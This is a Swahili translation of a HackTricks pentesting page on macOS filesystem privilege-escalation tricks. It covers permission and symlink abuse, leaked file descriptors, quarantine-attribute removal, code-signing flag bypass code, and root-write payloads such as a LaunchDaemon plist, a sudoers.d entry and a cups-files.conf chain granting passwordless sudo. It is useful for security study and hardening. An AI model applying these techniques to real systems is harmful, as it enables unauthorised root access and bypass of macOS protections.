# <span class="translation-source-anchor" id="macos-fs-tricks"></span>Ujanja wa FS wa macOS

{{#include ../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="posix-permissions-combinations"></span>Mchanganyiko wa ruhusa za POSIX

Kwa **saraka**, biti tatu za ruhusa zina maana tofauti na zilivyo kwa faili ya kawaida. `chmod(1)` huita biti ya utekelezaji "**utafutaji**" inapotumika kwenye saraka:<sup>[[2]](#references)</sup>

> `0100` Kwa faili, huruhusu mmiliki kutekeleza. Kwa saraka, humruhusu mmiliki **kutafuta** ndani ya saraka.

- **kusoma** - unaweza **kuorodhesha** maingizo ya saraka (kuorodhesha majina).
- **kuandika** - unaweza **kuunda, kubadilisha majina na kufuta maingizo** kwenye saraka. Kumbuka kuwa hili ni sifa ya saraka *inayoyahifadhi* , si ya faili: unaweza kufuta faili ambayo huwezi kuisoma au kuiandikia mradi tu unaweza kuandika kwenye saraka yake mama.
  - Ili kufuta **saraka ndogo** lazima iwe tupu, jambo ambalo nalo linahitaji kuwa na ruhusa za kutosha za kuondoa kila kitu kilicho ndani yake.
  - Ikiwa saraka ina **biti ya sticky** (`S_ISVTX`, kama `/tmp`) basi hili huzuiwa — POSIX inasema kuwa mchakato unaweza tu kufuta au kubadilisha majina ya faili humo ikiwa unamiliki faili hiyo, unamiliki saraka hiyo, au una mamlaka yanayofaa.<sup>[[1]](#references)</sup>
- **kutekeleza / kutafuta** - unaruhusiwa **kupitia** saraka. Utatuzi wa jina la njia hupata kila sehemu "katika saraka iliyobainishwa na sehemu iliyotangulia", kwa hiyo **kupoteza ruhusa ya kutafuta kwenye sehemu yoyote moja ya kiambishi awali cha njia hufanya kila kitu kilicho chini yake kisiweze kufikiwa kwa njia**, hata kama faili ya mwisho yenyewe inaweza kusomwa na kila mtu.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="dangerous-combinations"></span>Mchanganyiko Hatari

**Jinsi ya kubatilisha faili/folda inayomilikiwa na root**, lakini:

- Mmiliki wa **moja ya saraka mama** kwenye njia ni mtumiaji
- Mmiliki wa **moja ya saraka mama** kwenye njia ni **kikundi cha watumiaji** chenye **ruhusa ya kuandika**
- **kikundi** cha watumiaji kina ruhusa ya **kuandika** kwenye **faili**

Kwa mchanganyiko wowote kati ya uliotangulia, mshambuliaji anaweza **kuingiza** **kiungo cha ishara/kiungo kigumu** kwenye njia inayotarajiwa ili kupata uwezo wa kuandika kiholela kwa mamlaka ya juu.

### <span class="translation-source-anchor" id="folder-root-rx-special-case"></span>Kesi maalum ya folda ya root yenye R+X

Hili linatokana moja kwa moja na kanuni ya utatuzi wa jina la njia iliyo hapo juu. Ikiwa **saraka inampa root pekee ruhusa za R+X**, faili zilizo ndani yake haziwezi kufikiwa *kwa njia* na mtu mwingine yeyote — lakini **biti za ruhusa za faili zenyewe bado zinaweza kuruhusu ufikiaji**. Saraka ndiyo kizuizi pekee.

Kwa hiyo, mbinu yoyote inayokuwezesha kutoa faili **nje ya saraka hiyo** — mchakato wenye mamlaka ya juu unao **hamisha/badilisha jina/nakili** njia iliyochaguliwa na mshambuliaji hadi mahali ambapo unaweza *kupita* — hugeuka kuwa njia ya kusoma faili kiholela bila kuhitaji kamwe kushinda hali ya ruhusa za faili yenyewe:

```bash
# Reproduce the primitive locally
sudo mkdir -p /tmp/locked && sudo chmod 700 /tmp/locked
sudo sh -c 'echo secret > /tmp/locked/data.txt; chmod 644 /tmp/locked/data.txt'

ls -l /tmp/locked/data.txt   # Permission denied: cannot even stat through the directory
cat /tmp/locked/data.txt     # Permission denied

# The file itself is mode 644 - only the parent directory's search bit blocks you.
sudo ls -l /tmp/locked/
```

Tafuta programu zinazohamisha faili zikiwa na mamlaka ya juu (visakinishi, programu za kuzungusha kumbukumbu, vikusanifu vya hitilafu/uchunguzi, vipengele vya kuhifadhi nakala na "kusafirisha") zinazokubali njia ya chanzo kutoka kwa mtumiaji mwenye mamlaka ya chini.

## <span class="translation-source-anchor" id="symbolic-link--hard-link"></span>Kiungo cha Ishara / Kiungo Kigumu

### <span class="translation-source-anchor" id="permissive-filefolder"></span>Faili/folda yenye ruhusa pana

Ikiwa mchakato wenye mamlaka ya juu unaandika data kwenye **faili** ambayo inaweza **kudhibitiwa** na **mtumiaji mwenye mamlaka ya chini**, au ambayo inaweza kuwa **iliundwa awali** na mtumiaji mwenye mamlaka ya chini. Mtumiaji anaweza tu **kuielekeza kwenye faili nyingine** kupitia kiungo cha Symbolic au Hard, na mchakato wenye mapendeleo utaandika kwenye faili hiyo.

Angalia sehemu nyingine ili kubaini mahali ambapo mshambulizi anaweza **kutumia vibaya uwezo wa kuandika mahali popote ili kuongeza mapendeleo**.

### <span class="translation-source-anchor" id="open-o_nofollow"></span>Fungua `O_NOFOLLOW`

Kulingana na [`open(2)`](https://keith.github.io/xcode-man-pages/open.2.html): *"Ikiwa `O_NOFOLLOW` imetumika kwenye maski na faili lengwa lililopitishwa kwa `open()` ni kiungo cha ishara, basi `open()` itashindwa."* Hukaguliwa sehemu ya **mwisho** pekee — kila sehemu ya **kati** bado hutatuliwa na kufuatwa. Kwa hiyo msanidi programu ambaye "amelinda" uandishi kwa kutumia `O_NOFOLLOW` bado anaweza kushambuliwa kwa kuweka kiungo cha ishara kwenye **saraka yoyote ya mzazi** katika njia ya lengwa.<sup>[[3]](#references)</sup>

Ukurasa huohuo wa mwongozo unaandika alama zinazoziba pengo hilo kwa hakika:<sup>[[3]](#references)</sup>

- **`O_NOFOLLOW_ANY`** — *"ikiwa ... sehemu yoyote ya njia iliyopitishwa kwa `open()` ni kiungo cha ishara, basi `open()` itashindwa."*
- **`O_RESOLVE_BENEATH`** — *"ikiwa ... utatuzi wa njia uliobainishwa unatoka nje ya saraka inayohusishwa na fd, basi `openat()` itashindwa."*

Vinginevyo, tumia `openat()` kulingana na FD ya saraka ambayo tayari umeithibitisha, au `realpath()` pamoja na uthibitishaji upya; hizo ndizo njia zilizobaki za kuzuia kubadilishwa kwa viungo vya ishara katikati ya njia.

## .fileloc

Faili zenye kiendelezi cha **`.fileloc`** zinaweza kuelekeza kwenye programu au jozi nyingine, kwa hiyo zinapofunguliwa, programu/jozi hiyo ndiyo itakayotekelezwa.\
Mfano:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>URL</key>
    <string>file:///System/Applications/Calculator.app</string>
    <key>URLPrefix</key>
    <integer>0</integer>
</dict>
</plist>
```

## <span class="translation-source-anchor" id="file-descriptors"></span>Vishikizo vya Faili

### <span class="translation-source-anchor" id="leak-fd-no-o_cloexec"></span>Kuvuja kwa FD (hakuna `O_CLOEXEC`)

Ikiwa mwito wa `open` hauna alama `O_CLOEXEC`, kishikizo cha faili kitarithiwa na mchakato mtoto. Kwa hiyo, mchakato wenye mapendeleo ukifungua faili yenye mapendeleo na kutekeleza mchakato unaodhibitiwa na mshambulizi, mshambulizi **atarithi FD inayoshikilia faili yenye mapendeleo**.

Mfano maarufu ni **LPE ya `DYLD_PRINT_TO_FILE` katika OS X 10.10** ([SektionEins](https://www.sektioneins.de/en/blog/15-07-07-dyld_print_to_file_lpe.html)):<sup>[[4]](#references)</sup>

- `dyld` iliheshimu `DYLD_PRINT_TO_FILE=/path` hata katika **jozi zilizozuiwa (suid root)**, kwa sababu kigezo hicho hususa kilichanganuliwa nje ya `processDyldEnvironmentVariable()`.
- Ilitekeleza `open(loggingPath, O_WRONLY | O_CREAT | O_APPEND, 0644)`, na hivyo **kuunda faili inayomilikiwa na root kwenye njia yoyote**.
- FD haikufungwa **kamwe na haikuwa na alama ya kufunga wakati wa exec**, kwa hiyo kila mchakato mtoto wa jozi ya suid ilirithi **FD inayoweza kuandikwa ya faili inayomilikiwa na root**.
- Kuendesha, kwa mfano, `DYLD_PRINT_TO_FILE=/etc/target suid_binary` kisha kusoma nambari ya FD iliyorithiwa ndani ya mchakato mtoto kuliruhusu uandishi wowote unaomilikiwa na root; `fcntl(fd, F_SETFL, 0)` hata iliondoa `O_APPEND` ili kuruhusu kubatilisha badala ya kuongeza mwisho.

Hali hiyo hiyo hutokea kila mara mchakato wenye mapendeleo unapofungua faili **kabla** ya kutekeleza kwa `exec` kitu unachodhibiti (zana saidizi, vihariri vya mtindo wa `crontab` vinavyoitwa kupitia `$EDITOR`, faili za kumbukumbu/utatuzi zinazofunguliwa kwa njia kutoka kwenye kigezo cha mazingira...). Orodhesha FD ulizorithi kwa kutumia:

```bash
# From inside the child process
ls -l /dev/fd/
# or
lsof -p $$
```

Kitu chochote kilicho juu ya `2` kinachoelekeza kwenye faili ambayo huwezi kuifungua mwenyewe ni uwezo wa kuandika (au kusoma) mahali popote.

## <span class="translation-source-anchor" id="avoid-quarantine-xattrs-tricks"></span>Epuka mbinu za xattrs za quarantine

### <span class="translation-source-anchor" id="remove-it"></span>Kiondoe

```bash
xattr -d com.apple.quarantine /path/to/file_or_app
```

### <span class="translation-source-anchor" id="uchg--uchange--uimmutable-flag"></span>alama ya uchg / uchange / uimmutable

Ikiwa faili/folda ina sifa hii isiyobadilika, haitawezekana kuiwekea xattr

```bash
echo asd > /tmp/asd
chflags uchg /tmp/asd # "chflags uchange /tmp/asd" or "chflags uimmutable /tmp/asd"
xattr -w com.apple.quarantine "" /tmp/asd
xattr: [Errno 1] Operation not permitted: '/tmp/asd'

ls -lO /tmp/asd
# check the "uchg" in the output
```

### <span class="translation-source-anchor" id="file-systems-without-xattr-support"></span>Mifumo ya faili isiyounga mkono xattr

Si kila mfumo wa faili ambao macOS inaweza kuunganisha huhifadhi **sifa zilizopanuliwa** kiasili. HFS+ na APFS zinaziunga mkono; **FAT32, exFAT na (sehemu nyingi za) NFS haziziungi mkono** — macOS huziga kwa kuandika faili saidizi ya **AppleDouble** inayoitwa `._<filename>` ([The Eclectic Light Company](https://eclecticlight.co/2018/01/12/which-file-systems-and-cloud-services-preserve-extended-attributes/)).<sup>[[5]](#references)</sup>

Hili ni muhimu kwa karantini, kwa sababu xattr hudumu tu ikiwa inaweza kuandikwa **na kusomwa tena** kutoka kwenye ujazo huohuo:

```bash
# Check whether a mount point round-trips xattrs at all
xattr -w com.apple.quarantine "0081;00000000;test;" /Volumes/SOMEUSB/file
xattr -p com.apple.quarantine /Volumes/SOMEUSB/file
ls -a /Volumes/SOMEUSB/          # look for the ._file AppleDouble companion
```

Ikiwa ujazo huo utasomwa baadaye kupitia njia inayopuuza faili saidizi ya `._` (au faili hiyo saidizi itaondolewa/kufutwa), faili hiyo itafika **bila alama ya karantini** — na `.app` isiyo na karantini inatosha kukwepa App Sandbox, kama ilivyoelezwa katika [Utatuzi na Ukwepaji wa macOS Sandbox](../macos-sandbox/macos-sandbox-debug-and-bypass/README.md#bypassing-quarantine-attribute).

### <span class="translation-source-anchor" id="writeextattr-acl-and-appledouble-quarantine-behavior"></span>Tabia ya karantini ya ACL ya writeextattr na AppleDouble

Kwa mfano wa ACL ya `writeextattr`, utaratibu wa AppleDouble wa `com.apple.acl.text`, na hatua za kuunda na kuthibitisha faili saidizi, angalia [Uzalishaji upya wa ukwepaji wa karantini wa AppleDouble/ACL](macos-appledouble-acl-quarantine-bypass.md).

## <span class="translation-source-anchor" id="bypass-signature-checks"></span>Kukwepa ukaguzi wa sahihi

### <span class="translation-source-anchor" id="bypass-platform-binaries-checks"></span>Kukwepa ukaguzi wa mfumo wa jozi wa jukwaa

Baadhi ya ukaguzi wa usalama huthibitisha kama mfumo wa jozi ni **mfumo wa jozi wa jukwaa**, kwa mfano, ili kuruhusu muunganisho kwenye huduma ya XPC. Hata hivyo, kama ilivyoonyeshwa katika ukwepaji mmoja kwenye https://jhftss.github.io/A-New-Era-of-macOS-Sandbox-Escapes/, inawezekana kukwepa ukaguzi huu kwa kupata mfumo wa jozi wa jukwaa (kama /bin/ls) na kuingiza exploit kupitia dyld kwa kutumia kigezo cha mazingira kigezo `DYLD_INSERT_LIBRARIES`.<sup>[[7]](#references)</sup>

### <span class="translation-source-anchor" id="bypass-flags-cs_require_lv-and-cs_forced_lv"></span>Kukwepa alama za `CS_REQUIRE_LV` na `CS_FORCED_LV`

Inawezekana mfumo wa jozi unaotekelezwa urekebishe alama zake wenyewe ili kukwepa ukaguzi kwa kutumia msimbo kama huu:<sup>[[7]](#references)</sup>

```c
// Code from https://jhftss.github.io/A-New-Era-of-macOS-Sandbox-Escapes/
int pid = getpid();
NSString *exePath = NSProcessInfo.processInfo.arguments[0];

uint32_t status = SecTaskGetCodeSignStatus(SecTaskCreateFromSelf(0));
status |= 0x2000; // CS_REQUIRE_LV
csops(pid, 9, &status, 4); // CS_OPS_SET_STATUS

status = SecTaskGetCodeSignStatus(SecTaskCreateFromSelf(0));
NSLog(@"=====Inject successfully into %d(%@), csflags=0x%x", pid, exePath, status);
```



## <span class="translation-source-anchor" id="bypass-code-signatures"></span>Kukwepa sahihi za msimbo

Vifurushi vina faili ya **`_CodeSignature/CodeResources`** iliyo na **hashi** ya kila **faili** ndani ya **kifurushi**. Kumbuka kuwa hashi ya CodeResources pia **imepachikwa ndani ya faili inayotekelezeka**, kwa hiyo hatuwezi kuibadilisha pia.

Hata hivyo, kuna baadhi ya faili ambazo sahihi zake hazitakaguliwa; hizi zina ufunguo wa omit katika plist, kama vile:

```xml
<dict>
...
	<key>rules</key>
	<dict>
...
		<key>^Resources/.*\.lproj/locversion.plist$</key>
		<dict>
			<key>omit</key>
			<true/>
			<key>weight</key>
			<real>1100</real>
		</dict>
...
	</dict>
	<key>rules2</key>
...
		<key>^(.*/index.html)?\.DS_Store$</key>
		<dict>
			<key>omit</key>
			<true/>
			<key>weight</key>
			<real>2000</real>
		</dict>
...
		<key>^PkgInfo$</key>
		<dict>
			<key>omit</key>
			<true/>
			<key>weight</key>
			<real>20</real>
		</dict>
...
		<key>^Resources/.*\.lproj/locversion.plist$</key>
		<dict>
			<key>omit</key>
			<true/>
			<key>weight</key>
			<real>1100</real>
		</dict>
...
</dict>
```

Inawezekana kukokotoa sahihi ya rasilimali kutoka kwenye CLI kwa kutumia:

```bash
openssl dgst -binary -sha1 /System/Cryptexes/App/System/Applications/Safari.app/Contents/Resources/AppIcon.icns | openssl base64
```

## <span class="translation-source-anchor" id="mount-dmgs"></span>Kuunganisha DMG

Mtumiaji anaweza kuunganisha DMG maalum iliyoundwa hata juu ya baadhi ya folda zilizopo. Hivi ndivyo unavyoweza kuunda kifurushi maalum cha DMG chenye maudhui maalum:

```bash
# Create the volume
hdiutil create /private/tmp/tmp.dmg -size 2m -ov -volname CustomVolName -fs APFS 1>/dev/null
mkdir /private/tmp/mnt

# Mount it
hdiutil attach -mountpoint /private/tmp/mnt /private/tmp/tmp.dmg 1>/dev/null

# Add custom content to the volume
mkdir /private/tmp/mnt/custom_folder
echo "hello" > /private/tmp/mnt/custom_folder/custom_file

# Detach it
hdiutil detach /private/tmp/mnt 1>/dev/null

# Next time you mount it, it will have the custom content you wrote

# You can also create a dmg from an app using:
hdiutil create -srcfolder justsome.app justsome.dmg
```

Kwa kawaida macOS huweka diski kwa kuwasiliana na huduma ya Mach ya `com.apple.DiskArbitrarion.diskarbitrariond` (inayotolewa na `/usr/libexec/diskarbitrationd`). Ukiongeza kigezo `-d` kwenye faili ya plist ya LaunchDaemons na kuianzisha upya, kumbukumbu zitahifadhiwa katika `/var/log/diskarbitrationd.log`.\
Hata hivyo, inawezekana kutumia zana kama `hdik` na `hdiutil` kuwasiliana moja kwa moja na kext ya `com.apple.driver.DiskImages`.

## <span class="translation-source-anchor" id="arbitrary-writes"></span>Uandishi wa Data Mahali Popote

### <span class="translation-source-anchor" id="periodic-sh-scripts"></span>Hati za shell za mara kwa mara

Ikiwa hati yako inaweza kutafsiriwa kama **hati ya shell** , unaweza kubatilisha hati ya shell ya **`/etc/periodic/daily/999.local`** , ambayo itatekelezwa kila siku.

Unaweza **kuiga** utekelezaji wa hati hii kwa kutumia: **`sudo periodic daily`**

### <span class="translation-source-anchor" id="daemons"></span>Daemoni

Andika **LaunchDaemon** yoyote kama **`/Library/LaunchDaemons/xyz.hacktricks.privesc.plist`** yenye plist inayotekeleza hati yoyote kama hii:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple Computer//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
    <dict>
        <key>Label</key>
        <string>com.sample.Load</string>
        <key>ProgramArguments</key>
        <array>
            <string>/Applications/Scripts/privesc.sh</string>
        </array>
        <key>RunAtLoad</key>
        <true/>
    </dict>
</plist>
```

Tengeneza tu hati ya `/Applications/Scripts/privesc.sh` yenye **amri** unazotaka kuendesha kama root.

### <span class="translation-source-anchor" id="sudoers-file"></span>Faili la Sudoers

Ikiwa una **uwezo wa kuandika faili yoyote**, unaweza kuunda faili ndani ya folda ya **`/etc/sudoers.d/`** ili kujipa ruhusa za **sudo** .

### <span class="translation-source-anchor" id="path-files"></span>Faili za PATH

Faili la **`/etc/paths`** ni mojawapo ya sehemu kuu zinazojaza kigezo cha mazingira cha PATH. Lazima uwe root ili kulibatilisha, lakini ikiwa hati kutoka kwa **mchakato wenye ruhusa maalum** inaendesha **amri bila kutumia njia kamili**, huenda ukaweza **kuiteka** kwa kurekebisha faili hili.

Unaweza pia kuandika faili katika **`/etc/paths.d`** ili kupakia folda mpya kwenye kigezo cha mazingira cha `PATH`.

### cups-files.conf

Mbinu hii ilitumika katika [maelezo haya ya kiufundi](https://www.kandji.io/blog/macos-audit-story-part1).<sup>[[8]](#references)</sup>

Unda faili la `/etc/cups/cups-files.conf` lenye maudhui yafuatayo:

```
ErrorLog /etc/sudoers.d/lpe
LogFilePerm 777
<some junk>
```

Hii itaunda faili la `/etc/sudoers.d/lpe` lenye ruhusa 777. Mabaki ya ziada mwishoni yanalenga kusababisha uundaji wa kumbukumbu ya hitilafu.

Kisha, andika kwenye `/etc/sudoers.d/lpe` usanidi unaohitajika ili kuongeza ruhusa, kama vile `%staff ALL=(ALL) NOPASSWD:ALL`.

Kisha, rekebisha tena faili la `/etc/cups/cups-files.conf` kwa kuweka `LogFilePerm 700` ili faili jipya la sudoers liwe halali kwa kuiendesha `cupsctl`.

### <span class="translation-source-anchor" id="sandbox-escape"></span>Kutoroka kwenye Sandbox

Inawezekana kutoroka sandbox ya macOS kwa kutumia uwezo wa kuandika mahali popote kwenye FS. Kwa mifano, angalia ukurasa wa [Kuanzisha Programu Kiotomatiki kwenye macOS](../../../../macos-auto-start-locations.md); lakini njia inayotumika sana ni kuandika faili la mapendeleo ya Terminal katika `~/Library/Preferences/com.apple.Terminal.plist` litakalotekeleza amri wakati wa kuwasha, kisha kuliita kwa kutumia `open`.

## <span class="translation-source-anchor" id="generate-writable-files-as-other-users"></span>Tengeneza faili zinazoweza kuandikwa kama watumiaji wengine

Mbinu ya kawaida sana ya kupata ruhusa za juu ni kufanya **mchakato wenye haki za juu ukuundie faili** kwenye saraka unayoidhibiti, kisha kudumisha **ruhusa ya kuandika** kwenye faili hiyo. Vipengele viwili vinahitajika:

1. Saraka unayomiliki (au unayoweza kuweka **ACL inayorithika**), ili kila kitu kinachoundwa ndani yake kirithi ruhusa zako.
2. Mchakato wenye haki za juu/`suid` ambao unaweza kuuelekeza **wapi** uunde faili — kwa kawaida kupitia kigezo cha mazingira cha utatuzi/uhifadhi wa kumbukumbu, faili ya usanidi, au API ya XPC ya programu saidizi.

Sehemu ya **ACL inayorithika** ndiyo inayowezesha wewe kuandika kwenye faili iliyoundwa hata ikiwa inamilikiwa na mtumiaji mwingine. Alama za urithishaji za `file_inherit` / `directory_inherit` zimeandikwa katika [`chmod(1)`](https://keith.github.io/xcode-man-pages/chmod.1.html):<sup>[[2]](#references)</sup>

```bash
DIRNAME=/tmp/inherit_test
mkdir -p "$DIRNAME"

# file_inherit + directory_inherit => everything created inside is writable by me
chmod +a "$(whoami) allow read,write,append,execute,readattr,writeattr,readextattr,writeextattr,chown,delete,writesecurity,readsecurity,list,search,add_file,add_subdirectory,delete_child,file_inherit,directory_inherit" "$DIRNAME"

ls -lde "$DIRNAME"   # confirm the ACE is present
```

Sasa faili yoyote ambayo mchakato wenye haki za juu utaunda ndani ya `$DIRNAME` **utaweza kuiandikia**. Ikiwa saraka hiyo pia ni mahali ambapo baadaye **hutekelezwa kama root** (`/etc/periodic/*`, `/etc/cron.d`, `/etc/sudoers.d`, saraka ya LaunchDaemon...), hii husababisha moja kwa moja kupata haki za root. Tazama sehemu za [Faili ya Sudoers](#sudoers-file) na [cups-files.conf](#cups-filesconf) hapo juu ili kuona cha kuandika ukishapata faili.

Kwa mfano kamili unaoonyesha mnyororo wa "kigezo cha mazingira husababisha mchakato wa root kuunda faili, na FD inavuja kwako", tazama [Kuvujisha FD (bila `O_CLOEXEC`)](#leak-fd-no-o_cloexec) hapo juu.

## <span class="translation-source-anchor" id="posix-shared-memory"></span>Kumbukumbu ya Pamoja ya POSIX

**Kumbukumbu ya pamoja ya POSIX** huruhusu michakato katika mifumo ya uendeshaji inayotii POSIX kufikia eneo la pamoja la kumbukumbu, hivyo kuwezesha mawasiliano ya haraka zaidi ikilinganishwa na mbinu nyingine za mawasiliano baina ya michakato. Hii huhusisha kuunda au kufungua kipengee cha kumbukumbu ya pamoja kwa kutumia `shm_open()`, kuweka ukubwa wake kwa `ftruncate()`, na kukiweka kwenye nafasi ya anwani ya mchakato kwa kutumia `mmap()`. Kisha michakato inaweza kusoma moja kwa moja kutoka na kuandika kwenye eneo hili la kumbukumbu. Ili kudhibiti ufikiaji wa wakati mmoja na kuzuia kuharibika kwa data, mara nyingi hutumiwa mbinu za usawazishaji kama vile mutex au semaphore. Hatimaye, michakato huondoa ramani na kufunga kumbukumbu ya pamoja kwa kutumia `munmap()` na `close()`, na kwa hiari huondoa kipengee cha kumbukumbu kwa kutumia `shm_unlink()`. Mfumo huu ni bora hasa kwa IPC yenye ufanisi na ya haraka katika mazingira ambayo michakato mingi inahitaji kufikia data ya pamoja kwa kasi.

<details>

<summary>Mfano wa Msimbo wa Mzalishaji</summary>

```c
// gcc producer.c -o producer -lrt
#include <fcntl.h>
#include <sys/mman.h>
#include <sys/stat.h>
#include <unistd.h>
#include <stdio.h>
#include <stdlib.h>

int main() {
    const char *name = "/my_shared_memory";
    const int SIZE = 4096; // Size of the shared memory object

    // Create the shared memory object
    int shm_fd = shm_open(name, O_CREAT | O_RDWR, 0666);
    if (shm_fd == -1) {
        perror("shm_open");
        return EXIT_FAILURE;
    }

    // Configure the size of the shared memory object
    if (ftruncate(shm_fd, SIZE) == -1) {
        perror("ftruncate");
        return EXIT_FAILURE;
    }

    // Memory map the shared memory
    void *ptr = mmap(0, SIZE, PROT_READ | PROT_WRITE, MAP_SHARED, shm_fd, 0);
    if (ptr == MAP_FAILED) {
        perror("mmap");
        return EXIT_FAILURE;
    }

    // Write to the shared memory
    sprintf(ptr, "Hello from Producer!");

    // Unmap and close, but do not unlink
    munmap(ptr, SIZE);
    close(shm_fd);

    return 0;
}
```

</details>

<details>

<summary>Mfano wa Msimbo wa Mtumiaji</summary>

```c
// gcc consumer.c -o consumer -lrt
#include <fcntl.h>
#include <sys/mman.h>
#include <sys/stat.h>
#include <unistd.h>
#include <stdio.h>
#include <stdlib.h>

int main() {
    const char *name = "/my_shared_memory";
    const int SIZE = 4096; // Size of the shared memory object

    // Open the shared memory object
    int shm_fd = shm_open(name, O_RDONLY, 0666);
    if (shm_fd == -1) {
        perror("shm_open");
        return EXIT_FAILURE;
    }

    // Memory map the shared memory
    void *ptr = mmap(0, SIZE, PROT_READ, MAP_SHARED, shm_fd, 0);
    if (ptr == MAP_FAILED) {
        perror("mmap");
        return EXIT_FAILURE;
    }

    // Read from the shared memory
    printf("Consumer received: %s\n", (char *)ptr);

    // Cleanup
    munmap(ptr, SIZE);
    close(shm_fd);
    shm_unlink(name); // Optionally unlink

    return 0;
}

```

</details>

## <span class="translation-source-anchor" id="macos-guarded-descriptors"></span>Vishikizi Vilivyolindwa vya macOS

**Vishikizi vilivyolindwa vya macOS** ni kipengele cha usalama kilichoanzishwa katika macOS ili kuimarisha usalama na kutegemeka kwa **shughuli za vifafanuzi vya faili** katika programu za watumiaji. Vishikizi hivi vilivyolindwa hutoa njia ya kuhusisha vizuizi au "ulinzi" maalum na vifafanuzi vya faili, ambavyo hutekelezwa na kernel.

Kipengele hiki ni muhimu hasa katika kuzuia aina fulani za udhaifu wa usalama, kama vile **ufikiaji usioidhinishwa wa faili** au **hali za mbio**. Udhaifu huu hutokea, kwa mfano, wakati nyuzi moja inafikia maelezo ya faili na kumpa **uzi mwingine ulio hatarini uwezo wa kuyafikia** , au wakati kifafanuzi cha faili **kinaporithiwa** na mchakato mtoto ulio hatarini. Baadhi ya vitendaji vinavyohusiana na utendakazi huu ni:

- `guarded_open_np`: Hufungua kifafanuzi cha faili chenye ulinzi
- `guarded_close_np`: Hukifunga
- `change_fdguard_np`: Badilisha alama za ulinzi kwenye kielezi (hata kuondoa ulinzi huo)

## <span class="translation-source-anchor" id="references"></span>Marejeleo

- [1] [POSIX.1-2024 — Ufafanuzi wa Msingi, Sura ya 4 (Ruhusa za Ufikiaji wa Faili, Ulinzi wa Saraka, Utatuzi wa Majina ya Njia)](https://pubs.opengroup.org/onlinepubs/9799919799/basedefs/V1_chap04.html)
- [2] [Ukurasa wa mwongozo wa `chmod(1)`](https://keith.github.io/xcode-man-pages/chmod.1.html) (biti ya kutafuta/kuendesha saraka, alama za urithi wa ACL)
- [3] [Ukurasa wa mwongozo wa `open(2)`](https://keith.github.io/xcode-man-pages/open.2.html) (`O_NOFOLLOW`, `O_NOFOLLOW_ANY`, `O_RESOLVE_BENEATH`)
- [4] [SektionEins - Kuinua kwa Ndani kwa Haki za Juu kupitia DYLD_PRINT_TO_FILE katika OS X 10.10](https://www.sektioneins.de/en/blog/15-07-07-dyld_print_to_file_lpe.html) (FD iliyovuja bila close-on-exec)
- [5] [The Eclectic Light Company - Ni mifumo gani ya faili na huduma za wingu huhifadhi sifa zilizopanuliwa?](https://eclecticlight.co/2018/01/12/which-file-systems-and-cloud-services-preserve-extended-attributes/)
- [7] [Mickey (Jhftss) - Enzi Mpya ya Kukwepa Sanduku Mchanga la macOS](https://jhftss.github.io/A-New-Era-of-macOS-Sandbox-Escapes/)
- [8] [Kandji - Kufichua Udhaifu wa Apple: Hadithi ya Ukaguzi wa diskarbitrationd na storagekitd, Sehemu ya 1](https://www.kandji.io/blog/macos-audit-story-part1)

{{#include ../../../../banners/hacktricks-training.md}}
